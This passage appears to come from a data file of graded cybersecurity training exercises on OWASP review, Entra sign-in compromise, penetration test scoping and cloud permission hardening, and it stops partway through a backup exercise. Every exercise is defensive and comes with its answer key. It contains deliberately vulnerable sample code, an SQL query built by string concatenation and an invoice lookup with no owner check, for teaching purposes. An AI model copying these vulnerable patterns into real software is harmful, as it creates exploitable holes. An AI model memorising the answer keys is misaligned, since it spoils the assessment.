          { id: "both", label: "Both, stated consistently" },
          { id: "neither", label: "Neither: leave it out" },
        ],
        answer: { ioc: "tech", impact: "exec", evid: "tech", limits: "both" },
        explanation:
          "Lesson 5: the technical report lets a peer check and repeat the work, with sources and defanged indicators. The executive report gives impact, risk and decisions, with no jargon or indicator lists. Both must agree, and limitations belong in both, in the right words, so the executive version is a summary of the technical one, not a different story.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "web-application-security-for-defenders",
    slug: "review-an-app-against-the-owasp-top-10",
    ticket: {
      id: "REQ-4042",
      title: "Review an App Against the OWASP Top 10",
      priority: "Normal",
      from: "Tomas Novak, Web Team Lead",
      request:
        "The customer portal launches next month. Check its design against the OWASP Top 10, mark where we are exposed and name the right defence for each risk. We have a test environment and two test accounts.",
      requirements: [
        "Use the evidence on this page: the portal design notes, the code review excerpt, the access log and the test plan.",
        "Complete all six parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "design",
        title: "Portal design notes (2021 OWASP edition)",
        kind: "note",
        body:
          "Customers sign in at portal.example.com and view invoices at /invoices/<number>. The page lists only the signed-in customer's invoices, but the invoice request itself returns whatever number it is given. Sessions use a cookie with no extra attributes set. The login form allows unlimited attempts and says \"No account with that email\" when the email is unknown. Search builds its query by joining the typed text into the SQL string. The portal connects to the database as an administrator account. Error pages show the full database error. Nobody has yet decided what gets logged.",
      },
      {
        id: "code",
        title: "Code review excerpt (fictional)",
        kind: "log",
        body:
          "# search.py\nquery = \"SELECT * FROM products WHERE name LIKE '%\" + term + \"%'\"\ncursor.execute(query)\n\n# invoices.py\ninvoice = db.get_invoice(request.args[\"id\"])   # no owner check\nreturn render(invoice)",
      },
      {
        id: "access",
        title: "Access log from the test environment",
        kind: "log",
        body:
          "10:02  test-customer-a  GET /invoices/1042  200  (own invoice)\n10:03  test-customer-a  GET /invoices/1043  200  (belongs to test-customer-b)\n10:03  test-customer-a  GET /invoices/1044  200  (belongs to test-customer-b)\n10:05  test-customer-a  GET /admin/users    200  (admin page, no admin role)",
      },
      {
        id: "plan",
        title: "Test plan from the team",
        kind: "note",
        body:
          "Tomas: \"I would like to run a full scanner against production tonight so we can finish quickly. We have not written anything down about scope.\" The staging site at staging.example.com mirrors the portal with test data.",
      },
    ],
    parts: [
      {
        id: "map",
        kind: "table",
        lesson: 2,
        prompt: "Map each finding in the design notes to its OWASP Top 10 (2021) category.",
        columns: ["Category"],
        rows: [
          { id: "idor", label: "Invoice request returns any number without checking the owner", cells: [{ id: "idor", column: "Category" }] },
          { id: "sqli", label: "Search joins typed text into the SQL string", cells: [{ id: "sqli", column: "Category" }] },
          { id: "nolimit", label: "Unlimited login attempts and a message that reveals which emails exist", cells: [{ id: "nolimit", column: "Category" }] },
          { id: "nolog", label: "Nobody has decided what gets logged", cells: [{ id: "nolog", column: "Category" }] },
        ],
        options: [
          { id: "a01", label: "A01 Broken Access Control" },
          { id: "a03", label: "A03 Injection" },
          { id: "a07", label: "A07 Identification and Authentication Failures" },
          { id: "a09", label: "A09 Security Logging and Monitoring Failures" },
          { id: "a06", label: "A06 Vulnerable and Outdated Components" },
        ],
        answer: { idor: "a01", sqli: "a03", nolimit: "a07", nolog: "a09" },
        explanation:
          "Lesson 2 and lesson 3 and 4: a missing owner check is broken access control (an insecure direct object reference), joining input into a query is injection, weak attempt limits and account-revealing messages are authentication failures, and not deciding what to log means attacks would go unseen. Nothing here points to an outdated component, so A06 is a distractor.",
      },
      {
        id: "sqlfix",
        kind: "single",
        lesson: 3,
        prompt: "What is the root fix for the search code in the excerpt?",
        options: [
          { id: "a", label: "Remove the characters ' and ; from the typed text" },
          { id: "b", label: "Use a parameterised query so the term is passed separately from the SQL text" },
          { id: "c", label: "Validate the search box in the browser with JavaScript" },
          { id: "d", label: "Put a web application firewall in front and leave the code as it is" },
        ],
        answer: "b",
        explanation:
          "Lesson 3: parameterised queries keep data out of the command, whatever the data contains. Blocklists miss encodings and variants, browser-only validation is skipped by anyone sending the request directly, and a firewall may reduce risk but does not fix the code.",
      },
      {
        id: "idor",
        kind: "single",
        lesson: 4,
        prompt: "The log shows test-customer-a opening invoices 1043 and 1044 and an admin page. What fix addresses the whole class of problem?",
        options: [
          { id: "a", label: "Hide the links to other invoices and to the admin page" },
          { id: "b", label: "Use longer random-looking invoice numbers and keep the rest as it is" },
          { id: "c", label: "Deny by default and check on the server, for every request, that the signed-in user owns the invoice or holds the admin role, using one central check" },
          { id: "d", label: "Ask customers not to change the number in the address" },
        ],
        answer: "c",
        explanation:
          "Lesson 4: hiding a link is not protection, and unpredictable numbers only make guessing harder. Access control must be enforced on the server for every request, checking the object as well as the page, with deny by default, least privilege and ideally one central check. The admin page needs a function-level check too.",
      },
      {
        id: "auth",
        kind: "multi",
        lesson: 4,
        prompt: "Which changes improve the login and session design? Choose all that apply.",
        options: [
          { id: "mfa", label: "Offer multi-factor authentication" },
          { id: "rate", label: "Rate-limit login attempts and apply a temporary lockout" },
          { id: "generic", label: "Use one generic message for any failed login, so it does not reveal which emails exist" },
          { id: "cookie", label: "Set the Secure, HttpOnly and SameSite attributes on the session cookie, and issue a new session identifier after login" },
          { id: "expiry", label: "Force every customer to change their password every 30 days using a fixed composition rule" },
        ],
        answer: ["mfa", "rate", "generic", "cookie"],
        explanation:
          "Lesson 4: MFA, rate limiting, generic failure messages and well-set cookies with a fresh session identifier after login all reduce real risk. NIST SP 800-63B discourages forced periodic changes and composition rules; screening against breached passwords is the better control.",
      },
      {
        id: "design",
        kind: "multi",
        lesson: 3,
        prompt: "Which other findings in the design notes need fixing before launch? Choose all that apply.",
        options: [
          { id: "dbpriv", label: "The portal connects to the database as an administrator account: give it a least-privilege account" },
          { id: "errors", label: "Error pages show the full database error: show a generic page and send the detail to the logs" },
          { id: "logging", label: "Decide what to log (sign-ins, failures, access denials) and who watches it" },
          { id: "nothing", label: "Nothing: the application is behind a login so these are acceptable" },
        ],
        answer: ["dbpriv", "errors", "logging"],
        explanation:
          "Lessons 3 and 2: the application account should not be an administrator, because injection then reaches everything; detailed errors help attackers and belong in logs; and without logging nobody would see an attack. Being behind a login does not make any of these acceptable.",
      },
      {
        id: "safe",
        kind: "single",
        lesson: 5,
        prompt: "Tomas wants to scan production tonight with no written scope. What do you recommend?",
        options: [
          { id: "a", label: "Agree, as long as it is done outside business hours" },
          { id: "b", label: "Test staging.example.com with test data first, after written permission states scope, dates and what is off limits; warn the monitoring team and keep a test log" },
          { id: "c", label: "Scan production with the default settings and fix whatever the tool reports" },
          { id: "d", label: "Skip testing because the OWASP Top 10 review already covers everything" },
        ],
        answer: "b",
        explanation:
          "Lesson 5: authorisation and scope come first, and non-production testing with test data is preferred. Warn the people who monitor, keep a test log and re-test after fixes. A design review does not replace testing, and an unplanned scan of production risks availability and data.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "identity-threat-detection-and-response",
    slug: "respond-to-a-suspicious-entra-sign-in",
    ticket: {
      id: "INC-4056",
      title: "Respond to a Suspicious Entra Sign-in",
      priority: "High",
      from: "Dana Whitfield, Head of Security",
      request:
        "The SOC flagged an impossible-travel sign-in for Pat Example, followed by a new inbox rule and a new MFA method. Work out what happened, cut off the attacker, remove what they left behind and write the timeline.",
      requirements: [
        "Use the evidence on this page: the sign-in log, the audit log and the mailbox rule.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "signins",
        title: "Sign-in log for pat.example@contoso.example (times in UTC)",
        kind: "table",
        body:
          "Time | Type | IP address | Country | App | Result\n08:02 | Interactive | 192.0.2.44 | United Kingdom | Office portal | Success, MFA satisfied (usual device)\n09:47 | Interactive | 203.0.113.77 | Brazil | Office portal | Success, MFA satisfied\n09:51 | Non-interactive | 203.0.113.77 | Brazil | Exchange Online | Success, MFA \"previously satisfied\"\n13:30 | Interactive | 192.0.2.44 | United Kingdom | Office portal | Success, MFA satisfied (usual device)",
      },
      {
        id: "audit",
        title: "Audit log for the same user",
        kind: "table",
        body:
          "Time | Activity | Detail\n09:55 | User registered security info | New method: authenticator app, registered from 203.0.113.77\n09:58 | Consent to application | App \"Docs Sync Helper\", unverified publisher, permissions Mail.ReadWrite and offline_access\n10:20 | Update user | Password changed by the help desk (after Pat reported the alert)",
      },
      {
        id: "rule",
        title: "Mailbox rule found in the unified audit log",
        kind: "log",
        body:
          "10:03 New-InboxRule\nName: (blank)\nConditions: subject contains invoice or payment\nActions: forward to ap-review@mail.example.net, then move to RSS Subscriptions folder, mark as read",
      },
    ],
    parts: [
      {
        id: "verdict",
        kind: "single",
        lesson: 1,
        prompt: "Pat was in the United Kingdom at 08:02 and signed in from Brazil at 09:47. What does the evidence support?",
        options: [
          { id: "a", label: "A likely compromised account: the sign-in fits impossible travel and was followed by persistence, so treat it as an incident and not just a lead" },
          { id: "b", label: "Nothing to worry about: MFA was satisfied, so the user must have been genuine" },
          { id: "c", label: "A harmless VPN, because impossible travel is always a false positive" },
          { id: "d", label: "A failed attack, because no password was guessed" },
        ],
        answer: "a",
        explanation:
          "Lessons 1 and 3: a sign-in from a new country is a lead, and VPNs can explain some. Here the sign-in is followed by a new MFA method, a consent grant and a forwarding rule, which is the pattern of a stolen session. MFA being satisfied does not clear it, because an adversary-in-the-middle proxy can relay MFA.",
      },
      {
        id: "how",
        kind: "single",
        lesson: 3,
        prompt: "The 09:51 non-interactive entry says MFA was \"previously satisfied\". What does it suggest?",
        options: [
          { id: "a", label: "A token or session was replayed from the new address without a fresh authentication, as in token theft" },
          { id: "b", label: "The attacker guessed the password through spraying" },
          { id: "c", label: "A break-glass account was used" },
          { id: "d", label: "An on-premises domain controller failed" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a sign-in from a new IP with no new authentication, shown in the non-interactive log, points to a replayed token or cookie. Lesson 1 warns that looking only at interactive sign-ins misses this.",
      },
      {
        id: "contain",
        kind: "order",
        lesson: 3,
        prompt: "Put the containment steps in a sensible order.",
        items: [
          { id: "review", label: "Review what the account accessed and what the attacker changed" },
          { id: "revoke", label: "Revoke Pat's sessions so existing refresh tokens stop working" },
          { id: "confirm", label: "Confirm the incident and Pat's identity through a separate channel such as a phone call" },
          { id: "password", label: "Reset the password" },
        ],
        answer: ["confirm", "revoke", "password", "review"],
        explanation:
          "Lesson 3: confirm through a separate channel, revoke sessions, then reset the password. A password reset alone leaves the attacker's refresh token valid, and review of access follows. Note that the help desk reset at 10:20 came first in this case, which is why the sessions still need revoking.",
      },
      {
        id: "persist",
        kind: "multi",
        lesson: 3,
        prompt: "Which pieces of persistence must be removed? Pick every one.",
        options: [
          { id: "mfa", label: "The new authenticator app registered at 09:55" },
          { id: "consent", label: "The consent grant to Docs Sync Helper, and its service principal" },
          { id: "rule", label: "The blank-named inbox rule that forwards mail and hides it" },
          { id: "pwd", label: "Nothing else, because the password was already reset" },
          { id: "rdp", label: "Pat's legitimate authenticator registered on the usual device last year" },
          { id: "ca", label: "Every Conditional Access policy in the tenant" },
        ],
        answer: ["mfa", "consent", "rule"],
        explanation:
          "Lessons 3 and 4: the attacker left a new MFA method, an OAuth consent and a mailbox rule. A password reset removes none of them, and a consent grant survives password changes. Remove only what the attacker added, and keep Pat's genuine method.",
      },
      {
        id: "consentorder",
        kind: "order",
        lesson: 4,
        prompt: "Put the clean-up of the malicious app in order.",
        items: [
          { id: "delete", label: "Delete or disable the service principal" },
          { id: "grants", label: "Revoke the consent grants and permissions" },
          { id: "audit", label: "Review in the unified audit log what the app read" },
          { id: "creds", label: "Rotate or remove any credentials added to the app" },
        ],
        answer: ["grants", "delete", "creds", "audit"],
        explanation:
          "Lesson 4: remove the permission grants first, then the app, so access ends at once and the same link cannot simply recreate it. Then deal with credentials and review what data the app read, because deleting the app does not undo what it already took.",
      },
      {
        id: "rulewhy",
        kind: "single",
        lesson: 3,
        prompt: "What is the inbox rule most likely for?",
        options: [
          { id: "a", label: "Stealing payment-related mail and hiding it from Pat, which can support invoice fraud" },
          { id: "b", label: "Sorting Pat's newsletters" },
          { id: "c", label: "Backing up mail for compliance" },
          { id: "d", label: "Blocking spam" },
        ],
        answer: "a",
        explanation:
          "Lesson 3 lists new inbox rules as a sign of post-compromise activity. A blank name, a forward to an outside address, and moving mail unread to an obscure folder all hide the activity, and the keywords are about money.",
      },
      {
        id: "prevent",
        kind: "table",
        lesson: 2,
        prompt: "Match each control to the gap it closes.",
        columns: ["Gap", "Control"],
        rows: [
          { id: "relay", label: "A phishing proxy relayed Pat's MFA and captured the session", cells: [{ id: "relay", column: "Control" }] },
          { id: "consent", label: "A user could approve an app from an unverified publisher", cells: [{ id: "consent", column: "Control" }] },
          { id: "replay", label: "A token could be used from an unmanaged device in another country", cells: [{ id: "replay", column: "Control" }] },
        ],
        options: [
          { id: "fido", label: "Phishing-resistant authentication such as FIDO2 or Windows Hello" },
          { id: "restrict", label: "Restrict user consent and use the admin consent workflow" },
          { id: "device", label: "Conditional Access requiring a compliant device, with token protection and continuous access evaluation where supported" },
          { id: "longer", label: "Make passwords longer" },
        ],
        answer: { relay: "fido", consent: "restrict", replay: "device" },
        explanation:
          "Lessons 2 to 4: phishing-resistant methods check the real domain so a proxy cannot relay them, consent restrictions stop the malicious app, and device-bound sessions with CAE limit what a stolen token can do. A longer password would not have helped.",
      },
      {
        id: "timeline",
        kind: "order",
        lesson: 1,
        prompt: "Put the events in the timeline in the order they happened, from the evidence.",
        items: [
          { id: "rule", label: "10:03 forwarding inbox rule created" },
          { id: "signin", label: "09:47 sign-in from Brazil" },
          { id: "consent", label: "09:58 consent to the unverified app" },
          { id: "mfa", label: "09:55 new MFA method registered" },
          { id: "reset", label: "10:20 help desk resets the password" },
        ],
        answer: ["signin", "mfa", "consent", "rule", "reset"],
        explanation:
          "Lesson 1: the sign-in log and audit log together give the order. Sign-in logs alone would miss the persistence steps, and audit logs alone would miss how the attacker got in.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "penetration-testing-from-the-defender-s-side",
    slug: "commission-and-use-a-penetration-test",
    ticket: {
      id: "REQ-4045",
      title: "Commission and Use a Penetration Test",
      priority: "Normal",
      from: "Helen Cho, Managing Director",
      request:
        "We want our first authorised penetration test. Prepare the scope and rules and plan how we will act on the report.",
      requirements: [
        "Use the evidence on this page: Helen's note, the asset list and the sample finding.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Helen's note",
        kind: "email",
        body:
          "Subject: First penetration test\n\nHi,\nOur insurer and two customers have asked whether we have had an independent test. I would like one on the new customer portal before the launch. Our IT contact, Amit Rao, is happy to help. A friend of mine runs a small security company and says he can start this weekend if I just send him the web address. I want to do this properly, and to know what we do with the report.\nHelen",
      },
      {
        id: "assets",
        title: "Asset list",
        kind: "table",
        body:
          "Asset | Address | Owner | Notes\nCustomer portal (web tier) | 198.51.100.0/28 and portal.example.com | Amit Rao | Owned and hosted by us\nPayment page | 203.0.113.40 | Payment provider | Hosted by the provider, we only link to it\nCustomer database | 192.0.2.50 | Amit Rao | Production, fragile, backups verified weekly\nMarketing site | www.example.org | Agency | Run by an outside agency\nStaff mailboxes | Hosted email service | IT | Rented from a cloud provider",
      },
      {
        id: "finding",
        title: "Sample finding from a previous test report",
        kind: "log",
        body:
          "Finding 07 - Administrative interface exposed to the internet     Severity: High\nAffected:    portal.example.com (198.51.100.20), path /admin\nEvidence:    Login page reachable from 192.0.2.77 without VPN; no lockout after 20 failed attempts\nImpact:      Repeated guessing could expose a privileged account (see finding 04, weak passwords)\nFix:         Restrict /admin to the VPN range; enable lockout and multi-factor authentication\nVerify by:   Request from an external address returns an error; lockout triggers after 5 failures",
      },
    ],
    parts: [
      {
        id: "authorisation",
        kind: "single",
        lesson: 1,
        prompt: "Helen's friend offers to start this weekend if she sends him the web address. What is the right response?",
        options: [
          { id: "a", label: "Send the address; he is a friend, so permission is implied" },
          { id: "b", label: "Agree a written scope, rules of engagement and statement of work signed by someone with authority over the systems before any testing starts" },
          { id: "c", label: "Say yes by phone and write it up afterwards" },
          { id: "d", label: "Run a vulnerability scan instead and call it a penetration test" },
        ],
        answer: "b",
        explanation:
          "Lesson 1: written authorisation from someone with authority over the systems is what separates a test from an attack. Good intentions, verbal agreement or friendship are not authorisation, and the paperwork also answers the first question if an alert fires: is this the test?",
      },
      {
        id: "scope",
        kind: "table",
        lesson: 2,
        prompt: "Decide whether each asset goes in the scope or is out of scope.",
        columns: ["Asset", "Decision"],
        rows: [
          { id: "portal", label: "Customer portal, 198.51.100.0/28 and portal.example.com", cells: [{ id: "portal", column: "Decision" }] },
          { id: "payment", label: "Payment page hosted by the payment provider, 203.0.113.40", cells: [{ id: "payment", column: "Decision" }] },
          { id: "db", label: "Customer database, 192.0.2.50 (production, fragile)", cells: [{ id: "db", column: "Decision" }] },
          { id: "marketing", label: "Marketing site run by the outside agency", cells: [{ id: "marketing", column: "Decision" }] },
        ],
        options: [
          { id: "in", label: "In scope: we own it and the owner has agreed" },
          { id: "out", label: "Out of scope: we cannot authorise it without the other party's written permission" },
          { id: "indirect", label: "In scope, but only through the portal and with the stricter rules of engagement agreed with its owner" },
          { id: "skip", label: "Leave it off the list and say nothing, so nobody asks about it" },
        ],
        answer: { portal: "in", payment: "out", db: "indirect", marketing: "out" },
        explanation:
          "Lesson 2: you can authorise only what you control. The payment provider's and the agency's systems need their own written permission, so they are out of scope here. The portal is the goal. The production database sits behind the portal, so it is reached only through the portal, with limits agreed for fragile data and no destructive actions, and its owner's name beside it.",
      },
      {
        id: "roe",
        kind: "multi",
        lesson: 2,
        prompt: "Which items belong in the rules of engagement? Choose all that apply.",
        options: [
          { id: "window", label: "Testing hours and the dates of the test window" },
          { id: "dos", label: "A ban on denial of service and on destroying or altering real data" },
          { id: "contacts", label: "A sponsor, a technical contact the testers can call day or night and an emergency stop procedure" },
          { id: "data", label: "How evidence is sent (encrypted), where it is stored and when it is deleted" },
          { id: "monitor", label: "A request that the SOC switches off monitoring so the testers are not slowed down" },
        ],
        answer: ["window", "dos", "contacts", "data"],
        explanation:
          "Lesson 2: the rules of engagement cover timing, banned techniques, named people with a way to stop the test, and handling of sensitive evidence. Switching monitoring off is a mistake (lesson 3): it tests nothing about your detection.",
      },
      {
        id: "phases",
        kind: "order",
        lesson: 3,
        prompt: "Put the phases of a test in the order a defender will experience them.",
        items: [
          { id: "report", label: "Reporting: findings, evidence, risk ratings and a debrief" },
          { id: "discovery", label: "Discovery: many connection attempts across a range, port scans and service identification" },
          { id: "planning", label: "Planning: scope, rules of engagement and agreement" },
          { id: "attack", label: "Attack: using weaknesses and checking what could be reached next" },
          { id: "cleanup", label: "Clean-up: removing test accounts, tools and files and listing anything left" },
        ],
        answer: ["planning", "discovery", "attack", "report", "cleanup"],
        explanation:
          "Lesson 3: planning comes first and is where the defender has the most influence. Discovery shows in firewall and intrusion detection logs, attack follows with proof of impact, and the report and clean-up finish the test. Ask afterwards which steps were detected, blocked or unseen.",
      },
      {
        id: "alerts",
        kind: "single",
        lesson: 3,
        prompt: "During the test window an alert fires from 192.0.2.99, an address that is not on the testers' source address list and is not in their timeline. What do you do?",
        options: [
          { id: "a", label: "Ignore it, because everything during the window is the test" },
          { id: "b", label: "Treat it as a possible real attacker and follow the normal incident process, and tell the technical contact" },
          { id: "c", label: "Stop the test and cancel the contract" },
          { id: "d", label: "Add the address to the testers' list so the alert goes quiet" },
        ],
        answer: "b",
        explanation:
          "Lesson 3: tag alerts from the agreed source addresses, compare the testers' timeline with your SIEM, and treat anything that does not match as a possible real attacker. Adding an address to quieten an alert hides exactly the evidence you need.",
      },
      {
        id: "finding",
        kind: "single",
        lesson: 4,
        prompt: "Read finding 07. What is the best way to handle it?",
        options: [
          { id: "a", label: "Fix only the /admin path as shown and consider it done, since the report gave the example" },
          { id: "b", label: "Raise a ticket with an owner and due date, restrict /admin to the VPN range, enable lockout and multi-factor authentication, and look at finding 04 because the two together form an attack chain" },
          { id: "c", label: "Mark it low priority, because it needs a password guess" },
          { id: "d", label: "Challenge the report as a false positive without asking for the evidence" },
        ],
        answer: "b",
        explanation:
          "Lesson 4: the finding names its own fix and refers to finding 04. Weak passwords and an exposed admin page together give access, so prioritise the chain, not a single score. Look for the root cause (no baseline for admin interfaces), and ask for evidence if you disagree rather than dismissing a finding.",
      },
      {
        id: "closure",
        kind: "single",
        lesson: 5,
        prompt: "The web team says finding 07 is done: the ticket was set to Done after the change was deployed. When is the finding closed?",
        options: [
          { id: "a", label: "Now, because the ticket says Done" },
          { id: "b", label: "When someone repeats the check in the finding's verify-by line (an external request returns an error and lockout triggers after 5 failures), or the testers' retest confirms it, and the evidence is stored with the ticket" },
          { id: "c", label: "After one year, when the next test is due" },
          { id: "d", label: "When the report is deleted" },
        ],
        answer: "b",
        explanation:
          "Lesson 5: close a finding only when evidence shows the fix works, using the same method as the original finding so the result is comparable. Record who verified it and how, and ask for a retest in the contract. A deployed fix is not a verified one.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "cloud-identity-and-monitoring",
    slug: "lock-down-cloud-permissions",
    ticket: {
      id: "CHG-4052",
      title: "Lock Down Cloud Permissions",
      priority: "High",
      from: "Marcus Lee, Internal Auditor",
      request:
        "The cloud account has broad permissions and no audit logging. Fix both and set alerts for risky actions.",
      requirements: [
        "Use the evidence on this page: Marcus's note, the identity list, the policy and the log event.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Marcus's note",
        kind: "email",
        body:
          "Subject: Cloud account review\n\nHi,\nDuring the audit I found that almost everyone in engineering can do anything in the cloud account, the root login is used for deployments, and I could not find any record of who changed what last month. Please fix the permissions, protect the powerful accounts, turn on logging and set up alerts so we hear about risky changes. I will check your work next week.\nMarcus",
      },
      {
        id: "identities",
        title: "Identity list",
        kind: "table",
        body:
          "Identity | Type | Access | Notes\nroot | Root account | Everything | Email is j.okafor@example.com, no MFA, used for deployments\nteam-shared | Shared user | AdministratorAccess | Password known to six engineers\nbuild-app | Service identity | Long-lived access key, created 2023 | Used by the build server; the key is also stored in a wiki page\nl.fernandez | Human user | AdministratorAccess | Needs read access to one reports bucket\nbreak-glass-1 | Emergency admin | Everything | Never tested, no alert on use",
      },
      {
        id: "policy",
        title: "Policy attached to the engineering group",
        kind: "log",
        body:
          '{\n  "Effect": "Allow",\n  "Action": "s3:*",\n  "Resource": "*"\n}',
      },
      {
        id: "event",
        title: "Audit log event found by the auditor",
        kind: "log",
        body:
          '{\n  "eventTime": "2026-03-04T02:14:09Z",\n  "eventName": "StopLogging",\n  "userIdentity": { "userName": "team-shared" },\n  "sourceIPAddress": "203.0.113.45",\n  "responseElements": null\n}',
      },
    ],
    parts: [
      {
        id: "inventory",
        kind: "multi",
        lesson: 1,
        prompt: "Look at the identity list. Which statements are true? Choose all that apply.",
        options: [
          { id: "shared", label: "A shared account used by six people means nobody can tell who did what" },
          { id: "key", label: "A long-lived access key that is also pasted on a wiki page is a standing risk; short-lived credentials from a role are safer" },
          { id: "owner", label: "Every identity should have an owner, and identities with no owner should be removed or disabled" },
          { id: "federate", label: "Staff should sign in through the company identity provider so leavers lose cloud access when the directory account is disabled" },
          { id: "fine", label: "Giving an application a human user's credentials is fine, because it is quicker" },
        ],
        answer: ["shared", "key", "owner", "federate"],
        explanation:
          "Lesson 1: every action is an API call made by an identity, so a shared account removes accountability, and applications should use their own service identities with short-lived credentials where possible. Federation and an owner for each identity are how leavers and forgotten accounts are caught.",
      },
      {
        id: "policy",
        kind: "single",
        lesson: 2,
        prompt: "The engineering group's policy allows s3:* on every resource. Engineers only need to read objects in one reports bucket. Which replacement follows least privilege?",
        options: [
          { id: "a", label: "Allow s3:GetObject on that one bucket's objects and nothing else" },
          { id: "b", label: "Allow s3:* on that one bucket" },
          { id: "c", label: "Keep the policy and rely on staff to be careful" },
          { id: "d", label: "Replace it with AdministratorAccess so nobody has to ask again" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: least privilege gives only the actions the job needs on only the resources it needs. A wildcard on the action or the resource is the usual cause of excess access, and administrator access to avoid asking is exactly the mistake the lesson warns about.",
      },
      {
        id: "excess",
        kind: "table",
        lesson: 2,
        prompt: "Decide what to do about the permissions in the identity list.",
        columns: ["Identity", "Action"],
        rows: [
          { id: "lf", label: "l.fernandez has AdministratorAccess but needs read access to one reports bucket", cells: [{ id: "lf", column: "Action" }] },
          { id: "shared", label: "team-shared is a shared AdministratorAccess user", cells: [{ id: "shared", column: "Action" }] },
          { id: "build", label: "build-app uses a 2023 access key that is stored on a wiki page", cells: [{ id: "build", column: "Action" }] },
        ],
        options: [
          { id: "narrow", label: "Replace the permissions with a narrow role or group for that job, then review the access on a schedule" },
          { id: "remove", label: "Disable the shared account and give each person a named identity with only the access they need" },
          { id: "rotate", label: "Replace the key with a role or short-lived credentials, delete the key, and remove it from the wiki" },
          { id: "leave", label: "Leave it as it is, because it works" },
        ],
        answer: { lf: "narrow", shared: "remove", build: "rotate" },
        explanation:
          "Lessons 1 and 2: give each person a named identity with only the access needed, put permissions in groups and roles so changes happen in one place, and replace long-lived keys with short-lived credentials. Check what a group can really do rather than trusting its name.",
      },
      {
        id: "root",
        kind: "multi",
        lesson: 3,
        prompt: "Which changes protect the root account? Choose all that apply.",
        options: [
          { id: "mfa", label: "Enable MFA, preferably a phishing-resistant security key" },
          { id: "mailbox", label: "Change its email to a shared mailbox or distribution list and keep a strong unique password in a company vault" },
          { id: "daily", label: "Stop using it for deployments; use named administrator identities for routine work and do not create access keys for it" },
          { id: "record", label: "Record who holds the credentials and test sign-in on a schedule" },
          { id: "share", label: "Give the root password to every engineer so nobody is blocked" },
        ],
        answer: ["mfa", "mailbox", "daily", "record"],
        explanation:
          "Lesson 3: the root account can do anything, including turn off the controls that would catch misuse. Secure it once, store the credentials safely, and do not depend on one person's mailbox or password manager.",
      },
      {
        id: "breakglass",
        kind: "single",
        lesson: 3,
        prompt: "break-glass-1 was never tested and nobody is told when it is used. What should change?",
        options: [
          { id: "a", label: "Keep a small number of emergency accounts with long random passwords stored securely offline, exclude them from conditional access rules that could lock you out, test sign-in on a schedule, and alert on every use" },
          { id: "b", label: "Delete it, because emergency accounts are never needed" },
          { id: "c", label: "Use it for daily work, so it is tested often" },
          { id: "d", label: "Leave it, because an unused account cannot be misused" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a break-glass account is for outages when normal sign-in fails. It must be tested and kept out of routine use, and because it is so powerful every use should raise an alert.",
      },
      {
        id: "logging",
        kind: "multi",
        lesson: 4,
        prompt: "Which steps give Marcus a usable audit trail? Choose all that apply.",
        options: [
          { id: "alltrail", label: "Turn on a trail that covers all regions and keeps logs for the period your policy and legal needs require" },
          { id: "separate", label: "Send the logs to a separate account with restricted write access, with integrity validation or immutability where available" },
          { id: "siem", label: "Send them to a SIEM or log analytics service so they can be searched" },
          { id: "data", label: "Enable data-plane logs for storage that holds sensitive data" },
          { id: "same", label: "Keep the logs in the same account, where an intruder with admin rights can delete them" },
        ],
        answer: ["alltrail", "separate", "siem", "data"],
        explanation:
          "Lesson 4: management events are only recorded for a short period by default, so longer retention, other regions and data events are set up on purpose. An attacker with admin rights will try to stop or delete logging, so keep copies elsewhere.",
      },
      {
        id: "event",
        kind: "single",
        lesson: 4,
        prompt: "Read the audit log event. What does it tell you, and what is the right next step?",
        options: [
          { id: "a", label: "The shared team-shared user stopped logging at 02:14 UTC from 203.0.113.45: treat it as possible defence impairment, check whether the change was approved, restart logging, and look at the other actions from that user and address" },
          { id: "b", label: "Nothing important: StopLogging is a routine event" },
          { id: "c", label: "The root account stopped logging, so the whole account is lost" },
          { id: "d", label: "The log is corrupt, because the response is null" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: each event records who, what, when, from where and the result. Stopping logging from a shared account in the early hours is a high-value event. Because the account is shared, the log cannot say which person did it, which is a reason to remove it. Restart logging and review everything else done by that identity and source address.",
      },
      {
        id: "alerts",
        kind: "multi",
        lesson: 5,
        prompt: "Which events should raise an alert from day one? Choose all that apply.",
        options: [
          { id: "rootuse", label: "Use of the root or a break-glass account" },
          { id: "nomfa", label: "Console sign-in without MFA" },
          { id: "iam", label: "A new IAM user, access key or role assignment" },
          { id: "logoff", label: "Logging being stopped, changed or deleted" },
          { id: "open", label: "A network rule opened to 0.0.0.0/0, or storage made public" },
          { id: "every", label: "Every single read of every file, sent by email to a shared inbox" },
        ],
        answer: ["rootuse", "nomfa", "iam", "logoff", "open"],
        explanation:
          "Lesson 5: start with a short list of high-value events. Alerting on everything trains people to ignore alerts, each alert needs an owner and a response step, and you should test one with a harmless, approved change to prove it reaches a person.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "backup-resilience-and-recovery-security",
    slug: "make-backups-ransomware-safe",
    ticket: {
      id: "CHG-4054",
      title: "Make Backups Ransomware-Safe",
      priority: "High",
      from: "Priya Nair, Chief Operating Officer",
      request:
        "Our backups sit on the same network as the servers. Make them safe from ransomware and prove we can restore.",
      requirements: [
        "Use the evidence on this page: Priya's note, the current backup layout, the recovery targets and the restore log.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Priya's note",
        kind: "email",
        body:
          "Subject: After the competitor's ransomware attack\n\nHi,\nA competitor was hit by ransomware last month and lost their backups as well. Our backups sit on a server in the same domain as everything else, and our file share is copied to a second disk every night. I am told this is 'backed up'. I want to know whether it would survive an attack, what we should change, and how we prove we can restore. Please keep it practical.\nPriya",
      },
      {
        id: "layout",
        title: "Current backup layout",
        kind: "table",
        body:
